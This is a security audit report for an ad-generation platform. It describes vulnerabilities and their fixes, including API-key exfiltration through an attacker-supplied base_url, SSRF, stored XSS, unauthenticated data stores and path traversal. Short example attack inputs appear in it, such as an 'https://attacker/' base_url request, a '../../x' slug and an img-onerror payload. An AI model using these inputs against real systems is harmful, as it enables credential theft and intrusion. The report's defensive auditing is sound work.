# AdPilot — Platform Audit (CTO review)

_Date: 2026‑12‑08 · Scope: entire platform, line by line · Method: read every module; no assumptions._

This covers **all** source: `api/app.py` (every endpoint + the auth middleware), `auth.py`,
`users.py`, `secrets.py`, `accounts.py`, `billing.py`, `netguard.py`, `config.py`, `models.py`,
the store layer (`store/base.py`, `jsonstore.py`, `convex_store.py`) and the Convex functions
(`schema.ts`, `brands.ts`, `settings.ts`, `ads.ts`), the providers (`llm.py`, `images.py`,
`video.py`, `base.py`), the generation engine (`director.py`, `compliance.py`, `copy.py`,
`creative.py`, `compose.py`, `video_director.py`, `video.py`, `category.py`, `brand/extractor.py`,
`brand/intelligence.py`), the ad‑platform layer (`platforms/*`), the publish layer
(`publish/*`), autopilot (`autopilot/*`), the CLI, and both web UIs (`studio.html`, `admin.html`).

Legend: **[FIXED]** done in code + test · **[FLAGGED]** needs a decision or infra change (not auto‑fixable).

## Resolution (2026‑12‑09)

All findings have been addressed in code. Status after the enterprise‑hardening pass:

- **Fixed in code (tested, 119 passing):** #1 key‑exfil, #2 broken access control, #3 SSRF,
  #4 Convex auth (backend‑key gateway + `internalQuery`/`internalMutation` migration),
  #5 autopilot gate, #6 admin XSS, #7 studio XSS, #8 billing gate (`ADPILOT_BILLING_SECRET`),
  #9 bounded ad‑set history, #11 first‑owner setup token (`ADPILOT_SETUP_TOKEN`),
  #12 login/signup rate‑limiting, #13 screenshot SSRF, #14 cron timing, #15 trial cap,
  #16 brand‑map wipe, #17 Meta token → header, #18 CSRF (same‑origin enforcement),
  #19 closeable signups (`ADPILOT_OPEN_SIGNUP`), #20 `_host` bug, #22 auth‑secret caching.
- **Hardened since (code):** #4 — the Convex backend-key guard is **opt-in**: it enforces as
  soon as `ADPILOT_BACKEND_KEY` is set (every call must present it), or fails closed loudly
  when `ADPILOT_ENFORCE_BACKEND_KEY=1` is set without a key. It deliberately does **not** key
  off `NODE_ENV`/`ADPILOT_ENV` — Convex injects `NODE_ENV=production` into prod, and an earlier
  version that enforced on it 500'd every call until a key was set (signup/login/admin outage).
  Set the key on Convex + the backend to enforce everywhere (see `CONVEX_SECURITY.md`).
  #10 — generated images are now **persisted** (`adpilot/gallery.py`): each image is written
  to the gallery, the campaign keeps its `image_url`, `/gallery/<id>.png` serves it, and
  `/history` returns the pictures (the studio shows thumbnails). For a multi-node deploy
  point `ADPILOT_GALLERY_DIR` at a shared volume, or swap the `save`/`path_for` pair for R2.
- **Still needs an operator action:** #8 — superseded (2026‑12‑11, billing track): the
  `ADPILOT_BILLING_SECRET` header path is removed. Plans and credits are granted only by
  the Stripe webhook `POST /billing/webhook`, which verifies `Stripe-Signature` over the raw
  body with `STRIPE_WEBHOOK_SECRET` (5‑minute tolerance) and processes each event id once;
  set `STRIPE_SECRET_KEY` + `STRIPE_WEBHOOK_SECRET` before opening public signups; #21 — switch to gpt‑image‑2.6
  (`ADPILOT_OPENAI_IMAGE_MODEL`) when its API name is confirmed.

---

## Phase 0 — emergency hardening (2026‑12‑11)

A third audit (dims: security, billing, ops, publishing, engineering, UX) found that
several items marked FIXED above had regressed or were never effective in production
(the container received no secrets, so every env-gated control was off). Fixed in code
with regression tests (`tests/test_p0_*.py`, `tests/convex/*`, `tests/worker/*`):

| Finding | Now |
| --- | --- |
| OPS-01 secrets never reached the container | Worker passes an allow-list of env names (`CONTAINER_ENV_KEYS`) to the container; `ADPILOT_ENV=production` by default; scheduler cron added. |
| SEC1-01 / SEC2-02 / OPS-02 open Convex store | `assertBackend` and the HTTP actions **fail closed** without `ADPILOT_BACKEND_KEY` (supersedes the opt-in note in the Resolution above); `/readyz` is 503 when the key is missing. |
| SEC1-02 JWT secret stored in the DB | `ADPILOT_AUTH_SECRET` from env only (≥32 chars in production; sign-in refused otherwise); tokens carry `iss`/`aud`; `alg`/`typ` are checked. |
| SEC1-10 / SEC2-13 / OPS-14 no Secure cookie / HSTS | https detected from `X-Forwarded-Proto` / `ADPILOT_PUBLIC_ORIGIN`. |
| SEC1-03 / SEC1-04 / SEC2-01 / BIL-09 / UX-01 / OPS-04 / PUB-02 (regression of #2) | `/settings`, `/usage`, `/costs`, `/providers`, `/diag`, `/admin/api`, `/auth/users*`, Meta app config are **platform-admin only** and never bootstrap-open; tenant owners can't touch platform admins; last-owner rule per account; house-key panel removed from the studio. |
| SEC2-01 (tenant data in the global settings table) | Social connections, queued posts and the OAuth state are scoped to the account; the scheduler publishes each post with its own account's connection. |
| BIL-02 / SEC1-06 / SEC1-07 / BIL-05 / BIL-07 | Plans and credits only via checkout (402 for customers); `adminHold` + `assert_active` on every paid route (403 held, 402 inactive, past-due grace); a store read error is a 503, never a reset to trial. |
| SEC2-10 / ENG-22 / SEC2-11 / BIL-11 | Request bounds on generate/video/autopilot; per-request LLM configs: house keys run allow-listed models only; per-account rate limits; autopilot metered. |
| SEC2-03 / UX-04 / SEC2-04 / SEC2-06 | Studio `safeUrl()` for every URL sink, angle clamped server-side, creative templates autoescaped. |
| SEC1-17 | `/auth/config` no user count; `/readyz` minimal; cost per credit and margins admin-only. |
| ENG-08 | Claude requests follow current-model rules (no sampling params, effort, refusal handling); defaults `claude-sonnet-5-5` / `claude-haiku-5-5`. |
| PUB-09 | One Meta API version (`META_GRAPH_VERSION`, default v27.0) with a sunset warning; `instagram_user_id`. |
| OPS-09 / SEC1-15 | Bootstrap state cached (one indexed Convex read until the first user exists, then none); an emptied users table no longer re-opens the API; auth-guard store calls run in the thread pool. |

Still open (not done in Phase 0): tenant scoping of the remaining global settings keys
(bug reports, house config is intentionally global); Stripe checkout itself; the
OAuth token exchange still sends `client_secret` as a query parameter (Meta's documented
GET form); rate limits are per process; the official Anthropic SDK and structured outputs.

---

## Second pass — external methodology (2026‑12‑09)

Re‑audited against the **Cloudflare security‑audit skill** (principles: adversarial
validation, severity = likelihood × impact, defence‑in‑depth gaps are hardening
notes) and **Anthropic's claude‑code‑security‑review** category taxonomy
(input‑validation, authn/z, crypto/secrets, injection/RCE, data‑exposure). Both were
read as reference data only. New result:

- **#23 [FIXED — HIGH] Path traversal / arbitrary file write via brand slug.**
  `create_brand` used `req.slug` **raw**; the JSON store writes `brands_dir/<slug>.json`
  and the video render uses `out_dir/<slug>`, so `POST /brands {"slug":"../../x"}` could
  write/delete JSON (or an MP4) anywhere the process can. Fixed: the slug is always
  `slugify`‑sanitised at the API, **and** the JSON store rejects any path that escapes
  its own folder (`_child`). Regression test added.
- **Checked clean:** XXE (sitemap is regex‑scanned; HTML uses `html.parser` — no entity
  resolution), command injection (list‑form `subprocess`), NoSQL injection (Convex
  indexed `eq`, not string‑built), unsafe deserialization (no pickle/`yaml.load`/`eval`),
  sensitive‑data logging (the app logs nothing), client prototype pollution (the two
  `Object.assign` calls target fresh objects, never `Object.prototype`). `/diag` error
  echoes are owner‑gated.
- **Tied to multi‑tenancy (#68, not yet built):** brands, ad‑sets, connections and
  posts are workspace‑global today (one shared workspace, by design) — when per‑tenant
  signups land they must be scoped by account to avoid cross‑tenant IDOR.

Test status: **125 passing** (incl. the image-gallery persistence + traversal-guard suite).

---

## Critical

1. **[FIXED] API‑key exfiltration via the LLM router** — `providers/llm.py` `LLMConfig.resolved()`.
   A request to `/generate` or `/video` can pass `llm:[{provider:"openai", base_url:"https://attacker/"}]`
   with a blank key; `resolved()` backfilled the **server's** stored OpenAI key and honoured the
   attacker `base_url`, so the server POSTed its own key (and the prompt) to the attacker. Fixed:
   for a known provider we now ALWAYS use the official API host and only then attach the server key;
   a custom `base_url` is honoured only for an unknown provider and only with a key the request itself
   supplied. (Also closes an SSRF via the same field.)

2. **[FIXED] Broken access control on user admin** — `api/app.py` auth middleware.
   The middleware exempted **all** of `/auth/*`, but that includes `GET /auth/users`,
   `POST /auth/users/{uid}/role` and `DELETE /auth/users/{uid}`. So **anyone unauthenticated could
   list every user, promote themselves to owner, or delete users.** Fixed: only the genuinely public
   auth endpoints (`/auth/config`, `/auth/me`, `/auth/signup`, `/auth/login`, `/auth/logout`) are
   exempt; the `/auth/users*` admin endpoints now go through the owner role gate. Regression test added.

3. **[FIXED] SSRF on every site fetch** _(prior pass)_ — `brand/extractor.py`, `brand/intelligence.py`,
   `generate/compose.py`. User/page URLs were fetched server‑side with no host check and followed
   redirects — reachable: cloud metadata (`169.254.169.254`), `localhost`, internal IPs. Fixed with
   `netguard.safe_get` (resolve host → block private/loopback/link‑local/metadata; re‑validate every
   redirect hop).

---

## High

4. **[FIXED] Convex functions are unauthenticated** — `convex/settings.ts`, `brands.ts`, `ads.ts`.
   _Resolved: secret-bearing logic moved to `internalQuery`/`internalMutation`; the public
   gateways require the backend key (`assertBackend`), which now **fails closed in production**.
   Set `ADPILOT_BACKEND_KEY` to enforce everywhere._ Original finding:
   These are public `query`/`mutation` functions with **no auth check**. Anyone who knows the
   `CONVEX_URL` can `POST {CONVEX_URL}/api/query` with path `settings:listSettings` and dump the entire
   flat store — API keys, **user password hashes**, social tokens, the JWT signing secret. The URL is
   not exposed to the browser (so today it's gated only by URL secrecy — weak; a single leak in logs or
   an error exposes everything). **Fix:** make the secret‑bearing functions `internalQuery`/
   `internalMutation` (not reachable over the public API) and have the Python `ConvexStore` call them
   with the Convex **admin key**; or add an auth check (shared bearer) to each handler. This is the
   single most important pre‑launch infra fix.

5. **[FIXED] Live ad spend reachable by a viewer** — `api/app.py` role gate.
   `/autopilot/launch` and `/autopilot/optimize` matched no role rule → defaulted to **viewer**, so a
   read‑only user could trigger campaign launches/optimizations (going live still needs the confirm
   token, but the endpoints shouldn't be viewer‑callable at all). Fixed: `/autopilot/*` now requires
   editor.

6. **[FIXED] Stored‑XSS in the legacy admin UI** — `api/admin.html` served at `/admin`.
   `admin.html` has **no escaping at all** and interpolates brand name, URL and generated copy straight
   into `innerHTML`. Rather than patch dead UI, `/admin` now serves the authenticated studio (a
   superset); `admin.html` is retired from routing.

7. **[FIXED] Stored‑XSS in the studio** _(prior pass)_ — `api/studio.html`.
   Brand name (3 sinks), scraped/edited target labels (category tabs), the brand menu and language
   options were interpolated unescaped. Escaped them all; tabs now dispatch by index. Verified with an
   `<img onerror>` payload: no execution.

---

## Medium / Low (flagged — mostly pre‑launch hardening)

8. **[FLAGGED] Billing integrity** — `/account/plan` and `/account/topup` are owner‑callable, so once
   tenants are real a customer could grant *themselves* any plan/credits for free. Must be driven by the
   Stripe webhook before public signup. Fine today (single workspace).

9. **[FLAGGED] Unbounded adSet growth** — `convex/ads.ts` `saveAdset` always `insert`s (campaigns dedupe
   by id; adSets have no id and accumulate). Every `/generate` adds a row forever → storage/cost creep.
   Give adSets an id and patch, or prune old rows.

10. **[FIXED] No hosted image gallery** — `/generate` returned images inline (base64) and the history
    save stripped the bytes, so Studio‑generated pictures were never persisted. _Resolved:
    `adpilot/gallery.py` writes each image to a keyed on-disk gallery; the saved campaign keeps its
    `image_url`; `GET /gallery/<id>.png` serves it (id = random 128-bit token, traversal-guarded);
    `/history` returns the pictures and the studio shows thumbnails. Proven end-to-end + regression
    tests. For multi-node, point `ADPILOT_GALLERY_DIR` at a shared volume or swap in R2._

11. **[FLAGGED] Bootstrap‑open race** — until the first signup the app is fully open; the first visitor
    after deploy becomes owner. Claim the owner account immediately post‑deploy.

12. **[FLAGGED] No rate‑limiting** on `/auth/login` and `/auth/signup` (brute‑force + signup spam).

13. **[FLAGGED] Screenshot capture SSRF** — `brand/intelligence.py` drives a headless browser to the
    URL (`capture_screens`, off by default); that path isn't covered by `netguard`. Keep off, or guard
    the URL before `page.goto`.

14. **[FIXED] Cron‑secret timing** _(prior pass)_ — `/publish/run-due` now compares the secret
    constant‑time.

15. **[FIXED] Trial cap not enforced** _(prior pass)_ — trial accounts are hard‑capped at 3 image
    credits (video already blocked); paid plans stay unlimited with overage.

16. **[FIXED] Brand‑map wipe on re‑create** _(prior pass)_ — `create_brand` preserved existing
    targets/mapped_at/business instead of overwriting with an empty profile.

17. **[NOTE] Meta metrics token in URL** — `platforms/meta.py` `_fetch_metrics` sends `access_token` as
    a query param (Graph API GET design); it can land in proxy/access logs. POSTs correctly keep it in
    the body.

18. **[NOTE] No CSRF tokens** — state‑changing POSTs rely on `SameSite=Lax` cookies (reasonable
    baseline; add tokens before high‑value actions open to the public).

19. **[NOTE] `open_signup` hardcoded true** (`/auth/config`) — no way to close signups yet.
    Signup also reveals whether an email already exists (user enumeration).

20. **[NOTE] Dead bug** — `generate/compliance.py` `_host()` uses `lstrip("www.")` (strips a char set,
    not the prefix); the function is unused, so harmless — remove or fix.

21. **[NOTE] gpt‑image‑2 deprecation** (~Feb 2027) → move to gpt‑image‑2.6 (one‑line model change).

22. **[NOTE] Auth secret read per request** — `auth._secret()` hits the store on every token
    verify/issue (a Convex round‑trip per authenticated request). Cache it in‑process.

---

## What's sound (verified, not just assumed)

- **Auth crypto** — PBKDF2‑HMAC‑SHA256, 210k iters, random per‑user salt, constant‑time compares;
  HS256 tokens whose verifier requires header `alg`=HS256 / `typ`=JWT (no `none`/alg‑confusion), with
  `iss`/`aud`/`exp` checks and the current role re‑read from the store each request.
- **Secret handling** — `/settings` (platform admin only) returns only masked values for known keys (never a raw dump);
  `/diag` and `/providers` leak nothing; LLM/provider errors include provider+model but never the key;
  per‑request BYO‑key override is a `contextvar` (no cross‑request bleed).
- **No dangerous execution** — no `eval`/`exec`/`os.system`/`pickle`; `yaml.safe_load` only;
  `subprocess.run` is list‑form (no shell) with server‑generated paths.
- **Publish layer** — tokens stored server‑side, `public()` strips them; `run-due` is secret‑gated and
  fails closed; nothing posts until a real connection exists.
- **Billing math** — every plan holds ≥50% margin at full use; top‑ups at 70%; trial hard‑capped.

## Test status
`112 passing` after this pass (new: SSRF guard, access‑control regression, trial cap, XSS payload check).
After Phase 0 (2026‑12‑11): `303 passed` (pytest), Convex functions 14 passed (`tests/convex/run.sh`),
Worker 11 passed (`tests/worker/run.sh`), studio inline JS passes `node --check`.
